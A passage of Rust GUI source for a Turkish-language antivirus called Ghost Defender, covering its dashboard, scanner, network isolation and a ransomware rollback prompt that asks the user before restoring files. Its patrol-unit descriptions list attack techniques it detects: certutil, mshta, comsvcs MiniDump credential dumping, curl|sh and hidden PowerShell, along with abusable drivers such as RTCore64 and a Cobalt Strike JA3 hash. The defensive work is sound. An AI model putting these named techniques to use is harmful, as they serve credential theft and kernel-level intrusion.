#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

use eframe::egui::{self, Align2, Color32, FontData, FontDefinitions, FontFamily, FontId, Pos2, RichText, Rounding, Stroke, Vec2};
use ghost_common::{
    evaluate_bundle_discount, EventPayload, EventSource, GhostConfig, GhostDetectionBundleStatus,
    ProcessEvent, RuleSet, SecurityEvent,
};
use ghost_engine::{
    snapshot_live_connections, threat_intel_stats, AutonomousPatrol24x7, BackgroundScanManager,
    CredentialShield, FirmwareByovdGuard, ForensicsStore, LiveConnection, NetworkIntelEngine,
    read_pending_plan, submit_decision, PersistenceGuard, QuarantineVault, RollbackDecision,
    RollbackPlan, SigmaEngine,
};
use ghost_platform::{create_backend, PlatformBackend};
use std::collections::VecDeque;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Child, Command};
use std::time::Duration;

const LOGO_PNG_BYTES: &[u8] = include_bytes!("../../../assets/logo.png");
const KVKK_TEXT: &str = include_str!("../../../legal/KVKK_AYDINLATMA_METNI.txt");
const EULA_TEXT: &str = include_str!("../../../legal/EULA_LISANS_SOZLESMESI.txt");
const PRIVACY_TEXT: &str = include_str!("../../../legal/GIZLILIK_POLITIKASI.txt");

// Corporate Midnight Obsidian Palette (Zero White Backgrounds)
const BG_CANVAS: Color32 = Color32::from_rgb(7, 10, 18);
const BG_SIDEBAR: Color32 = Color32::from_rgb(10, 15, 27);
const BG_CARD: Color32 = Color32::from_rgb(14, 20, 35);
const BG_INPUT: Color32 = Color32::from_rgb(8, 12, 22);
const BORDER_SUBTLE: Color32 = Color32::from_rgb(28, 41, 68);
const ACCENT_BLUE: Color32 = Color32::from_rgb(56, 189, 248);
const ACCENT_EMERALD: Color32 = Color32::from_rgb(16, 185, 129);
const ACCENT_AMBER: Color32 = Color32::from_rgb(245, 158, 11);
const ACCENT_CRIMSON: Color32 = Color32::from_rgb(239, 68, 68);
const ACCENT_PURPLE: Color32 = Color32::from_rgb(168, 85, 247);
const TEXT_PRIMARY: Color32 = Color32::from_rgb(236, 242, 250);
const TEXT_MUTED: Color32 = Color32::from_rgb(138, 154, 182);

#[derive(PartialEq, Eq, Clone, Copy)]
enum Tab {
    Overview,
    Patrol24x7,
    Scanner,
    Network,
    TestLab,
    Persistence,
    Forensics,
    Quarantine,
    Settings,
    LegalKvkk,
}

struct GhostApp {
    tab: Tab,
    config_path: PathBuf,
    config: GhostConfig,
    rules: RuleSet,
    backend: Box<dyn PlatformBackend>,
    net_intel: NetworkIntelEngine,
    persistence: PersistenceGuard,
    patrol_24_7: AutonomousPatrol24x7,
    scan_mgr: BackgroundScanManager,
    live_conns: Vec<LiveConnection>,
    host_isolated: bool,
    autostart_enabled: bool,
    daemon_child: Option<Child>,
    protection_active: bool,
    rollback_plan: Option<RollbackPlan>,
    rollback_checked: std::time::Instant,
    rollback_answered: bool,
    radar_angle: f32,
    logo_texture: Option<egui::TextureHandle>,

    // Interactive state
    custom_scan_path: String,
    new_exclusion_path: String,
    legal_subtab: u8,
    dga_domain: String,
    dga_output: String,
    ja3_hash: String,
    ja3_output: String,
    test_lab_log: String,
    status_banner: String,
    bundle_coupon_input: String,
    bundle_status: GhostDetectionBundleStatus,
}

impl GhostApp {
    fn new(cc: &eframe::CreationContext<'_>) -> Self {
        Self::load_native_fonts(&cc.egui_ctx);
        Self::configure_corporate_theme(&cc.egui_ctx);

        let config_path = PathBuf::from("config/ghost-defender.toml");
        let config = load_config(&config_path);
        let rules = load_rules(&config.rules_path);
        let mut persistence = PersistenceGuard::new_for_current_os();
        persistence.build_baseline();

        let live_conns = snapshot_live_connections(&rules.blocked_ips);
        let logo_texture = load_logo_texture(&cc.egui_ctx);

        let mut app = Self {
            tab: Tab::Overview,
            config_path,
            config,
            rules,
            backend: create_backend(),
            net_intel: NetworkIntelEngine::new(),
            persistence,
            patrol_24_7: AutonomousPatrol24x7::new(),
            scan_mgr: BackgroundScanManager::new(),
            live_conns,
            host_isolated: false,
            autostart_enabled: check_windows_autostart(),
            daemon_child: None,
            protection_active: false,
            rollback_plan: None,
            rollback_checked: std::time::Instant::now(),
            rollback_answered: false,
            radar_angle: 0.0,
            logo_texture,
            custom_scan_path: default_quick_scan_dir().to_string_lossy().into_owned(),
            new_exclusion_path: String::new(),
            legal_subtab: 0,
            dga_domain: "xk9q2m1z8a4p.com".to_string(),
            dga_output: "Bir alan adı girin ve DGA entropi testini çalıştırın.".to_string(),
            ja3_hash: "72a589da586844d7f0818ce684948eea".to_string(),
            ja3_output: "Cobalt Strike / Metasploit / Sliver TLS JA3 parmak izi analizi."
                .to_string(),
            test_lab_log: "Güvenli Saldırı Simülasyon Laboratuvarı hazır.\nAşağıdaki butonlarla Ghost Defender kalkanlarını canlı test edebilirsiniz."
                .to_string(),
            status_banner: "GHOST DEFENDER v1.0.0 — 7/24 Polis Devriyesi başlatılıyor..."
                .to_string(),
            bundle_coupon_input: String::new(),
            bundle_status: evaluate_bundle_discount(None),
        };

        app.start_protection();
        app
    }

    fn load_native_fonts(ctx: &egui::Context) {
        let mut fonts = FontDefinitions::default();
        // Load crisp native Segoe UI (Windows) or DejaVu Sans (Linux) for full Turkish glyph support
        let candidate_paths = [
            r"C:\Windows\Fonts\segoeui.ttf",
            "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        ];
        for path in candidate_paths {
            if let Ok(bytes) = fs::read(path) {
                fonts
                    .font_data
                    .insert("native_sans".to_owned(), FontData::from_owned(bytes));
                fonts
                    .families
                    .entry(FontFamily::Proportional)
                    .or_default()
                    .insert(0, "native_sans".to_owned());
                break;
            }
        }
        ctx.set_fonts(fonts);
    }

    fn configure_corporate_theme(ctx: &egui::Context) {
        let mut style = (*ctx.style()).clone();
        style.spacing.item_spacing = Vec2::new(10.0, 8.0);
        style.spacing.button_padding = Vec2::new(14.0, 8.0);

        let mut v = egui::Visuals::dark();
        v.dark_mode = true;
        v.override_text_color = Some(TEXT_PRIMARY);
        v.panel_fill = BG_CANVAS;
        v.window_fill = BG_CARD;
        v.extreme_bg_color = BG_INPUT;
        v.faint_bg_color = Color32::from_rgb(18, 26, 44);
        v.code_bg_color = BG_INPUT;

        v.widgets.noninteractive.bg_fill = BG_CARD;
        v.widgets.noninteractive.weak_bg_fill = BG_CARD;
        v.widgets.noninteractive.bg_stroke = Stroke::new(1.0_f32, BORDER_SUBTLE);
        v.widgets.noninteractive.rounding = Rounding::same(8.0);

        v.widgets.inactive.bg_fill = Color32::from_rgb(20, 30, 52);
        v.widgets.inactive.weak_bg_fill = Color32::from_rgb(20, 30, 52);
        v.widgets.inactive.bg_stroke = Stroke::new(1.0_f32, BORDER_SUBTLE);
        v.widgets.inactive.rounding = Rounding::same(8.0);

        v.widgets.hovered.bg_fill = Color32::from_rgb(27, 42, 72);
        v.widgets.hovered.bg_stroke = Stroke::new(1.0_f32, ACCENT_BLUE);
        v.widgets.hovered.rounding = Rounding::same(8.0);

        v.widgets.active.bg_fill = Color32::from_rgb(16, 62, 102);
        v.widgets.active.bg_stroke = Stroke::new(1.0_f32, ACCENT_BLUE);
        v.widgets.active.rounding = Rounding::same(8.0);

        v.selection.bg_fill = Color32::from_rgb(14, 92, 138);
        v.selection.stroke = Stroke::new(1.0_f32, ACCENT_BLUE);

        style.visuals = v;
        ctx.set_style(style);
    }

    /// Asks before any file is restored. Protection never replaces files on its own.
    fn render_rollback_request(&mut self, ctx: &egui::Context) {
        let dir = self.config.rollback_cache_dir.clone();
        if self.rollback_checked.elapsed() >= Duration::from_secs(1) {
            self.rollback_checked = std::time::Instant::now();
            let plan = read_pending_plan(&dir);
            if plan.is_some() && self.rollback_plan.is_none() {
                ctx.send_viewport_cmd(egui::ViewportCommand::RequestUserAttention(
                    egui::UserAttentionType::Critical,
                ));
            }
            if plan.is_none() {
                self.rollback_answered = false;
            }
            self.rollback_plan = plan;
        }
        let Some(plan) = self.rollback_plan.clone() else {
            return;
        };
        let mut decision = None;
        egui::Window::new("⚠ Fidye yazılımı şüphesi")
            .collapsible(false)
            .resizable(false)
            .anchor(Align2::CENTER_CENTER, Vec2::ZERO)
            .default_width(560.0)
            .show(ctx, |ui| {
                ui.label(RichText::new(format!("{} dosya şifrelenmiş veya silinmiş görünüyor. Yedekleri var.", plan.files.len())).size(15.0).strong());
                if let Some(name) = &plan.suspect_name {
                    let state = if plan.suspect_suspended { "Sen karar verene kadar duraklatıldı." } else { "Duraklatılmadı." };
                    ui.label(format!("Şüpheli program: {}\n{}", name, state));
                } else {
                    ui.label("Hangi programın yaptığı belirlenemedi.");
                }
                ui.add_space(6.0);
                egui::ScrollArea::vertical().max_height(170.0).show(ui, |ui| {
                    for f in &plan.files {
                        ui.label(RichText::new(f.display().to_string()).monospace().size(11.0));
                    }
                });
                ui.add_space(8.0);
                if self.rollback_answered {
                    ui.label(if self.protection_active {
                        "Kararın uygulanıyor..."
                    } else {
                        "Kararının uygulanması için korumayı başlat."
                    });
                    return;
                }
                ui.label(RichText::new("Geri yüklersen dosyaların şu anki hâli de ayrı bir klasörde saklanır.").color(TEXT_MUTED));
                ui.horizontal(|ui| {
                    if ui.add(egui::Button::new(RichText::new("Dosyaları geri yükle").strong().color(Color32::WHITE)).fill(ACCENT_CRIMSON)).clicked() {
                        decision = Some(RollbackDecision::Restore);
                    }
                    if ui.button("Değişiklikleri ben yaptım, dokunma").clicked() {
                        decision = Some(RollbackDecision::Dismiss);
                    }
                });
            });
        if let Some(d) = decision {
            match submit_decision(&dir, d) {
                Ok(()) => self.rollback_answered = true,
                Err(e) => self.status_banner = format!("Karar kaydedilemedi: {}", e),
            }
        }
    }

    fn start_protection(&mut self) {
        if self.protection_active {
            return;
        }
        self.patrol_24_7.start(self.rules.clone());

        let exe_dir = std::env::current_exe()
            .ok()
            .and_then(|p| p.parent().map(|d| d.to_path_buf()))
            .unwrap_or_else(|| PathBuf::from("."));
        let daemon_name = if cfg!(target_os = "windows") {
            "ghost-defender.exe"
        } else {
            "ghost-defender"
        };
        let daemon_path = exe_dir.join(daemon_name);

        if daemon_path.exists() {
            let mut cmd = Command::new(&daemon_path);
            cmd.args(["protect"]);
            #[cfg(target_os = "windows")]
            {
                use std::os::windows::process::CommandExt;
                const CREATE_NO_WINDOW: u32 = 0x0800_0000;
                cmd.creation_flags(CREATE_NO_WINDOW);
            }
            if let Ok(child) = cmd.spawn() {
                self.daemon_child = Some(child);
            }
        }

        self.protection_active = true;
        self.status_banner =
            "7/24 Polis Devriyesi AKTİF — Riot Vanguard & IDE Uyumlu Kalkan Çalışıyor.".to_string();
    }

    fn stop_protection(&mut self) {
        self.patrol_24_7.stop();
        if let Some(mut child) = self.daemon_child.take() {
            let _ = child.kill();
            let _ = child.wait();
        }
        self.protection_active = false;
        self.status_banner = "7/24 Koruma ve Polis Devriyesi kullanıcı tarafından DURDURULDU.".to_string();
    }

    fn save_config(&mut self) {
        if let Some(parent) = self.config_path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        match toml::to_string_pretty(&self.config) {
            Ok(serialized) => {
                let tmp = self.config_path.with_extension("toml.tmp");
                if fs::write(&tmp, serialized).is_ok() && fs::rename(&tmp, &self.config_path).is_ok()
                {
                    self.status_banner =
                        "Ayarlar atomik olarak kaydedildi ve uygulandı.".to_string();
                } else {
                    self.status_banner = "Ayar dosyası kaydedilemedi.".to_string();
                }
            }
            Err(e) => {
                self.status_banner = format!("Ayar serileştirme hatası: {}", e);
            }
        }
    }
}

impl eframe::App for GhostApp {
    /// Without the window nobody can answer a restore request, so protection ends with it.
    fn on_exit(&mut self, _gl: Option<&eframe::glow::Context>) {
        self.stop_protection();
    }

    fn update(&mut self, ctx: &egui::Context, _frame: &mut eframe::Frame) {
        let scan_snap = self.scan_mgr.snapshot();
        if self.protection_active || scan_snap.running {
            self.radar_angle = (self.radar_angle + 0.08) % std::f32::consts::TAU;
            ctx.request_repaint_after(Duration::from_millis(100));
        } else {
            ctx.request_repaint_after(Duration::from_millis(500));
        }

        let snap = self.patrol_24_7.snapshot();
        self.render_rollback_request(ctx);

        // Sidebar
        egui::SidePanel::left("ghost_sidebar")
            .resizable(false)
            .default_width(250.0)
            .frame(
                egui::Frame::none()
                    .fill(BG_SIDEBAR)
                    .inner_margin(egui::Margin::symmetric(16.0, 18.0))
                    .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE)),
            )
            .show(ctx, |ui| {
                ui.horizontal(|ui| {
                    if let Some(tex) = &self.logo_texture {
                        ui.image((tex.id(), Vec2::new(44.0, 44.0)));
                    }
                    ui.add_space(4.0);
                    ui.vertical(|ui| {
                        ui.label(
                            RichText::new("GHOST DEFENDER")
                                .strong()
                                .size(15.0)
                                .color(Color32::WHITE),
                        );
                        ui.label(
                            RichText::new("v1.1.0 • Enterprise Shield")
                                .size(11.0)
                                .color(ACCENT_BLUE),
                        );
                    });
                });

                ui.add_space(14.0);
                ui.separator();
                ui.add_space(10.0);

                let nav_items = [
                    (Tab::Overview, "  Genel Durum"),
                    (Tab::Patrol24x7, "  7/24 Polis Devriyesi"),
                    (Tab::Scanner, "  Tarama Merkezi"),
                    (Tab::Network, "  Ağ & Bağlantılar"),
                    (Tab::TestLab, "  Saldırı Simülasyon Lab"),
                    (Tab::Persistence, "  Kalıcılık (Persistence)"),
                    (Tab::Forensics, "  Adli Olay Günlüğü"),
                    (Tab::Quarantine, "  Karantina Kasası"),
                    (Tab::Settings, "  Ayarlar & İstisnalar"),
                    (Tab::LegalKvkk, "  Hukuki, Lisans & KVKK"),
                ];

                for (t, label) in nav_items {
                    let selected = self.tab == t;
                    let fill = if selected {
                        Color32::from_rgb(19, 36, 64)
                    } else {
                        Color32::TRANSPARENT
                    };
                    let stroke = if selected {
                        Stroke::new(1.0_f32, ACCENT_BLUE)
                    } else {
                        Stroke::NONE
                    };
                    let btn = egui::Button::new(
                        RichText::new(label)
                            .size(13.0)
                            .strong()
                            .color(if selected { ACCENT_BLUE } else { TEXT_PRIMARY }),
                    )
                    .min_size(Vec2::new(216.0, 34.0))
                    .fill(fill)
                    .stroke(stroke)
                    .rounding(Rounding::same(8.0));

                    if ui.add(btn).clicked() {
                        self.tab = t;
                        if t == Tab::Network {
                            self.live_conns = snapshot_live_connections(&self.rules.blocked_ips);
                        }
                    }
                    ui.add_space(2.0);
                }

                // Bottom Quick Control
                ui.with_layout(egui::Layout::bottom_up(egui::Align::LEFT), |ui| {
                    egui::Frame::none()
                        .fill(BG_CARD)
                        .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE))
                        .rounding(Rounding::same(10.0))
                        .inner_margin(12.0)
                        .show(ui, |ui| {
                            let (dot_col, state_txt) = if self.protection_active {
                                (ACCENT_EMERALD, "7/24 DEVRİYE AKTİF")
                            } else {
                                (ACCENT_CRIMSON, "KORUMA KAPALI")
                            };
                            ui.label(
                                RichText::new(format!("● {}", state_txt))
                                    .strong()
                                    .size(11.5)
                                    .color(dot_col),
                            );
                            ui.label(
                                RichText::new(format!(
                                    "Tur: #{} | CPU: {:.1}% | RAM: {:.0}%",
                                    snap.total_sweeps, snap.cpu_usage_pct, snap.ram_used_pct
                                ))
                                .size(11.0)
                                .color(TEXT_MUTED),
                            );
                            ui.add_space(6.0);

                            let toggle_btn = if self.protection_active {
                                egui::Button::new(
                                    RichText::new("Korumayı Kapat").strong().color(Color32::WHITE),
                                )
                                .fill(Color32::from_rgb(153, 27, 27))
                                .min_size(Vec2::new(190.0, 32.0))
                            } else {
                                egui::Button::new(
                                    RichText::new("Korumayı Başlat")
                                        .strong()
                                        .color(Color32::from_rgb(4, 20, 14)),
                                )
                                .fill(ACCENT_EMERALD)
                                .min_size(Vec2::new(190.0, 32.0))
                            };

                            if ui.add(toggle_btn).clicked() {
                                if self.protection_active {
                                    self.stop_protection();
                                } else {
                                    self.start_protection();
                                }
                            }
                        });
                });
            });

        // Main Workspace
        egui::CentralPanel::default()
            .frame(
                egui::Frame::none()
                    .fill(BG_CANVAS)
                    .inner_margin(egui::Margin::symmetric(26.0, 22.0)),
            )
            .show(ctx, |ui| {
                ui.horizontal(|ui| {
                    ui.vertical(|ui| {
                        ui.label(
                            RichText::new("Güvenlik Komuta Merkezi")
                                .size(22.0)
                                .strong()
                                .color(Color32::WHITE),
                        );
                        ui.label(RichText::new(&self.status_banner).size(12.5).color(TEXT_MUTED));
                    });

                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        let iso_btn = egui::Button::new(
                            RichText::new(if self.host_isolated {
                                "AĞ İZOLASYONU: AÇIK"
                            } else {
                                "Acil Ağ İzolasyonu"
                            })
                            .strong()
                            .size(12.5)
                            .color(if self.host_isolated {
                                Color32::WHITE
                            } else {
                                Color32::from_rgb(252, 165, 165)
                            }),
                        )
                        .fill(if self.host_isolated {
                            ACCENT_CRIMSON
                        } else {
                            Color32::from_rgb(44, 16, 24)
                        })
                        .stroke(Stroke::new(1.0_f32, ACCENT_CRIMSON))
                        .min_size(Vec2::new(165.0, 36.0));

                        if ui.add(iso_btn).clicked() {
                            let next = !self.host_isolated;
                            match self.backend.set_host_isolation(next) {
                                Ok(_) => {
                                    self.host_isolated = next;
                                    self.status_banner = if next {
                                        "ACİL DURUM: Cihaz ağdan izole edildi!".to_string()
                                    } else {
                                        "Ağ izolasyonu kapatıldı — normal bağlantı aktif."
                                            .to_string()
                                    };
                                }
                                Err(e) => {
                                    self.status_banner = format!(
                                        "Ağ izolasyonu için Yönetici yetkisi gerekir: {}",
                                        e
                                    );
                                }
                            }
                        }
                    });
                });

                ui.add_space(14.0);

                egui::ScrollArea::vertical().show(ui, |ui| match self.tab {
                    Tab::Overview => self.render_overview(ui, &snap),
                    Tab::Patrol24x7 => self.render_patrol_24_7(ui, &snap),
                    Tab::Scanner => self.render_scanner(ui, &scan_snap),
                    Tab::Network => self.render_network(ui),
                    Tab::TestLab => self.render_test_lab(ui),
                    Tab::Persistence => self.render_persistence(ui),
                    Tab::Forensics => self.render_forensics(ui),
                    Tab::Quarantine => self.render_quarantine(ui),
                    Tab::Settings => self.render_settings(ui),
                    Tab::LegalKvkk => self.render_legal_kvkk(ui),
                });
            });
    }
}

impl GhostApp {
    fn render_overview(
        &mut self,
        ui: &mut egui::Ui,
        snap: &ghost_engine::PatrolTelemetrySnapshot,
    ) {
        let hero_border = if self.protection_active {
            Color32::from_rgb(16, 120, 88)
        } else {
            Color32::from_rgb(140, 38, 48)
        };
        let hero_bg = if self.protection_active {
            Color32::from_rgb(10, 26, 28)
        } else {
            Color32::from_rgb(28, 13, 18)
        };

        // HERO PROTECTION BANNER
        egui::Frame::none()
            .fill(hero_bg)
            .stroke(Stroke::new(1.5_f32, hero_border))
            .rounding(Rounding::same(14.0))
            .inner_margin(20.0)
            .show(ui, |ui| {
                ui.horizontal(|ui| {
                    let (rect, _) =
                        ui.allocate_exact_size(Vec2::new(72.0, 72.0), egui::Sense::hover());
                    let painter = ui.painter();
                    let center = rect.center();
                    let ring_col = if self.protection_active {
                        ACCENT_EMERALD
                    } else {
                        ACCENT_CRIMSON
                    };

                    painter.circle_filled(
                        center,
                        33.0,
                        Color32::from_rgba_unmultiplied(ring_col.r(), ring_col.g(), ring_col.b(), 26),
                    );
                    painter.circle_stroke(center, 31.0, Stroke::new(2.5_f32, ring_col));
                    painter.circle_stroke(
                        center,
                        18.0,
                        Stroke::new(
                            1.0_f32,
                            Color32::from_rgba_unmultiplied(ring_col.r(), ring_col.g(), ring_col.b(), 90),
                        ),
                    );

                    if self.protection_active {
                        let sweep_end = Pos2::new(
                            center.x + 30.0 * self.radar_angle.cos(),
                            center.y + 30.0 * self.radar_angle.sin(),
                        );
                        painter.line_segment([center, sweep_end], Stroke::new(2.5_f32, ACCENT_BLUE));
                    }

                    painter.text(
                        center,
                        Align2::CENTER_CENTER,
                        if self.protection_active { "7/24" } else { "OFF" },
                        FontId::proportional(14.0),
                        Color32::WHITE,
                    );

                    ui.add_space(14.0);

                    ui.vertical(|ui| {
                        ui.label(
                            RichText::new(if self.protection_active {
                                "Sisteminiz GHOST DEFENDER ile 7/24 Korunuyor"
                            } else {
                                "Gerçek Zamanlı Koruma Şu An Kapalı"
                            })
                            .size(18.0)
                            .strong()
                            .color(Color32::WHITE),
                        );
                        ui.add_space(4.0);
                        ui.label(
                            RichText::new(format!(
                                "Durum: {} • Devriye: #{} • Canlı Süreç: {} • Oyun/Anti-Cheat Güvenli Mod: AÇIK",
                                snap.current_unit, snap.total_sweeps, snap.active_process_count
                            ))
                            .size(12.5)
                            .color(TEXT_MUTED),
                        );
                    });

                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        let main_toggle = if self.protection_active {
                            egui::Button::new(
                                RichText::new("KORUMAYI KAPAT")
                                    .size(13.5)
                                    .strong()
                                    .color(Color32::WHITE),
                            )
                            .fill(ACCENT_CRIMSON)
                            .min_size(Vec2::new(165.0, 44.0))
                            .rounding(Rounding::same(10.0))
                        } else {
                            egui::Button::new(
                                RichText::new("KORUMAYI BAŞLAT")
                                    .size(13.5)
                                    .strong()
                                    .color(Color32::from_rgb(5, 22, 16)),
                            )
                            .fill(ACCENT_EMERALD)
                            .min_size(Vec2::new(165.0, 44.0))
                            .rounding(Rounding::same(10.0))
                        };

                        if ui.add(main_toggle).clicked() {
                            if self.protection_active {
                                self.stop_protection();
                            } else {
                                self.start_protection();
                            }
                        }
                    });
                });
            });

        ui.add_space(16.0);

        let ks = self.backend.kernel_status();
        let ti = threat_intel_stats();
        ui.columns(4, |cols| {
            render_kpi_card(
                &mut cols[0],
                "7/24 DEVRİYE TURU",
                &format!("#{}", snap.total_sweeps),
                &format!("{} süreç bellek denetimi", snap.processes_scanned_total),
                ACCENT_EMERALD,
            );
            render_kpi_card(
                &mut cols[1],
                "GÖMÜLÜ TEHDİT İSTİHBARATI",
                &format!("{} IOC", ti.c2_ips + ti.ja3_fingerprints + ti.loldrivers_hashes),
                &format!("{} C2 IP • {} JA3 • {} BYOVD", ti.c2_ips, ti.ja3_fingerprints, ti.loldrivers_hashes),
                ACCENT_BLUE,
            );
            render_kpi_card(
                &mut cols[2],
                "KALICILIK & SÜRÜCÜLER",
                &format!("{} / {}", snap.persistence_files_indexed, snap.drivers_audited),
                ks.os,
                ACCENT_PURPLE,
            );
            render_kpi_card(
                &mut cols[3],
                "TESPİT EDİLEN TEHDİT",
                &format!("{}", snap.threats_detected),
                &format!("{} RWX Anomali", snap.rwx_anomalies_found),
                if snap.threats_detected > 0 {
                    ACCENT_AMBER
                } else {
                    ACCENT_EMERALD
                },
            );
        });

        ui.add_space(16.0);

        ui.columns(2, |cols| {
            render_sparkline_card(
                &mut cols[0],
                &format!("Canlı CPU Yükü ({:.1}%)", snap.cpu_usage_pct),
                &snap.cpu_history,
                ACCENT_BLUE,
            );
            render_sparkline_card(
                &mut cols[1],
                &format!("Canlı RAM Kullanımı ({:.1}%)", snap.ram_used_pct),
                &snap.ram_history,
                ACCENT_EMERALD,
            );
        });

        ui.add_space(16.0);

        panel_card(ui, "Canlı 7/24 Polis Devriye Akışı (Son Olaylar)", |ui| {
            if snap.live_feed.is_empty() {
                ui.label(RichText::new("Devriye verisi bekleniyor...").color(TEXT_MUTED));
            } else {
                for line in snap.live_feed.iter().rev().take(8) {
                    let col = if line.contains("[TEHDIT]") || line.contains("[ALARM]") {
                        ACCENT_CRIMSON
                    } else if line.contains("[BYOVD]") || line.contains("[MERKEZ]") {
                        ACCENT_BLUE
                    } else {
                        Color32::from_rgb(176, 204, 194)
                    };
                    ui.label(RichText::new(line).monospace().size(12.0).color(col));
                }
            }
        });
    }

    fn render_patrol_24_7(
        &mut self,
        ui: &mut egui::Ui,
        snap: &ghost_engine::PatrolTelemetrySnapshot,
    ) {
        panel_card(ui, "5 Birimli 7/24 Otonom Polis Devriye Merkezi", |ui| {
            let units = [
                ("Birim 1 — RAM & Shellcode Avcısı", "Güvenilmeyen süreçlerde anonim RWX & memfd ELF tarar (Oyun/IDE/Vanguard Zero-Touch)", snap.active),
                ("Birim 2 — Süreç & Sigma LOLBins Nöbetçisi", "certutil, mshta, comsvcs MiniDump, curl|sh ve gizli PowerShell yakalar", snap.active),
                ("Birim 3 — Kalıcılık (Persistence) Denetçisi", "Startup, Scheduled Tasks, systemd, cron ve ld.so.preload değişikliklerini yakalar", snap.active),
                ("Birim 4 — BYOVD & Çekirdek Sürücü Denetçisi", "RTCore64, DBUtil, gdrv, iqvw64e gibi zafiyetli sürücüleri tarar", snap.active),
                ("Birim 5 — Kill-Chain & PII Gizlilik Filtresi", "Olayları tek saldırı zincirinde birleştirir ve şifre/tokenları *** ile maskeler", snap.active),
            ];
            for (name, desc, active) in units {
                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new(if active { "● DEVRİYEDE" } else { "○ BEKLEMEDE" })
                            .strong()
                            .size(11.5)
                            .color(if active { ACCENT_EMERALD } else { TEXT_MUTED }),
                    );
                    ui.add_space(6.0);
                    ui.label(RichText::new(name).strong().size(13.0).color(Color32::WHITE));
                    ui.label(RichText::new("—").color(TEXT_MUTED));
                    ui.label(RichText::new(desc).size(12.0).color(TEXT_MUTED));
                });
                ui.add_space(4.0);
            }
        });

        ui.add_space(14.0);

        panel_card(ui, "Tam 7/24 Devriye Log Akışı (Son 100 Kayıt)", |ui| {
            let mut feed_text = snap
                .live_feed
                .iter()
                .rev()
                .cloned()
                .collect::<Vec<_>>()
                .join("\n");
            if feed_text.is_empty() {
                feed_text = "Devriye başlatıldığında tüm gerçek zamanlı tarama logları burada akar.".to_string();
            }
            dark_console_box(ui, &mut feed_text, 16);
        });
    }

    fn render_scanner(
        &mut self,
        ui: &mut egui::Ui,
        scan_snap: &ghost_engine::ScanProgressSnapshot,
    ) {
        panel_card(ui, "4-Katmanlı Tarama Merkezi (Arka Planda Donmadan Çalışır)", |ui| {
            ui.horizontal_wrapped(|ui| {
                if ui
                    .add_enabled(
                        !scan_snap.running,
                        egui::Button::new(
                            RichText::new("Hızlı Tarama (İndirilenler + Masaüstü)")
                                .strong()
                                .color(Color32::from_rgb(5, 20, 28)),
                        )
                        .fill(ACCENT_BLUE)
                        .min_size(Vec2::new(250.0, 36.0)),
                    )
                    .clicked()
                {
                    let roots = quick_scan_roots();
                    self.scan_mgr.start_scan(
                        "Hızlı Tarama".to_string(),
                        roots,
                        4,
                        self.rules.clone(),
                        self.config.anti_ransomware.entropy_threshold,
                        self.config.trusted_paths.clone(),
                        self.config.composite_quarantine_score,
                    );
                }

                if ui
                    .add_enabled(
                        !scan_snap.running,
                        egui::Button::new(RichText::new("Klasör Seç...").strong())
                            .min_size(Vec2::new(130.0, 36.0)),
                    )
                    .clicked()
                {
                    if let Some(chosen) = pick_folder_dialog() {
                        self.custom_scan_path = chosen;
                    }
                }

                if ui
                    .add_enabled(
                        !scan_snap.running,
                        egui::Button::new(RichText::new("Seçili Klasörü Tara").strong())
                            .fill(Color32::from_rgb(20, 62, 54))
                            .min_size(Vec2::new(160.0, 36.0)),
                    )
                    .clicked()
                {
                    self.scan_mgr.start_scan(
                        format!("Özel Tarama ({})", self.custom_scan_path),
                        vec![PathBuf::from(&self.custom_scan_path)],
                        6,
                        self.rules.clone(),
                        self.config.anti_ransomware.entropy_threshold,
                        self.config.trusted_paths.clone(),
                        self.config.composite_quarantine_score,
                    );
                }

                if scan_snap.running {
                    if ui
                        .add(
                            egui::Button::new(
                                RichText::new("Taramayı Durdur").strong().color(Color32::WHITE),
                            )
                            .fill(ACCENT_CRIMSON)
                            .min_size(Vec2::new(140.0, 36.0)),
                        )
                        .clicked()
                    {
                        self.scan_mgr.cancel();
                    }
                }
            });

            ui.add_space(10.0);
            ui.horizontal(|ui| {
                ui.label(RichText::new("Özel Hedef Klasör:").color(TEXT_MUTED));
                ui.add(
                    egui::TextEdit::singleline(&mut self.custom_scan_path)
                        .desired_width(f32::INFINITY),
                );
            });

            if scan_snap.running || scan_snap.completed || scan_snap.cancelled {
                ui.add_space(12.0);
                let frac = if scan_snap.total_discovered > 0 {
                    (scan_snap.scanned_files as f32 / scan_snap.total_discovered as f32).clamp(0.0, 1.0)
                } else {
                    0.0
                };
                ui.add(
                    egui::ProgressBar::new(frac)
                        .show_percentage()
                        .animate(scan_snap.running),
                );
                ui.add_space(6.0);
                ui.label(
                    RichText::new(format!(
                        "{} | Taranan: {}/{} | Önbellek İsabeti: {} | Süre: {:.1}s | Bulunan Tehdit: {}",
                        scan_snap.label,
                        scan_snap.scanned_files,
                        scan_snap.total_discovered,
                        scan_snap.cache_hits,
                        scan_snap.elapsed_secs,
                        scan_snap.findings.len()
                    ))
                    .size(12.5)
                    .color(TEXT_PRIMARY),
                );
                ui.label(
                    RichText::new(&scan_snap.current_file)
                        .monospace()
                        .size(11.5)
                        .color(TEXT_MUTED),
                );
            }
        });

        ui.add_space(14.0);

        panel_card(ui, "Tarama Bulguları & Tek Tıkla Müdahale", |ui| {
            if scan_snap.findings.is_empty() {
                ui.label(
                    RichText::new("Henüz tehdit bulunmadı — tarama temiz.").color(ACCENT_EMERALD),
                );
            } else {
                for (path, alert) in &scan_snap.findings {
                    egui::Frame::none()
                        .fill(BG_INPUT)
                        .stroke(Stroke::new(1.0_f32, ACCENT_CRIMSON))
                        .rounding(Rounding::same(8.0))
                        .inner_margin(12.0)
                        .show(ui, |ui| {
                            ui.horizontal(|ui| {
                                ui.vertical(|ui| {
                                    ui.label(
                                        RichText::new(format!(
                                            "[{:?}] {} ({})",
                                            alert.severity, alert.title, alert.rule_id
                                        ))
                                        .strong()
                                        .color(ACCENT_CRIMSON),
                                    );
                                    ui.label(
                                        RichText::new(path.display().to_string())
                                            .monospace()
                                            .size(11.5),
                                    );
                                    ui.label(
                                        RichText::new(&alert.description)
                                            .size(12.0)
                                            .color(TEXT_MUTED),
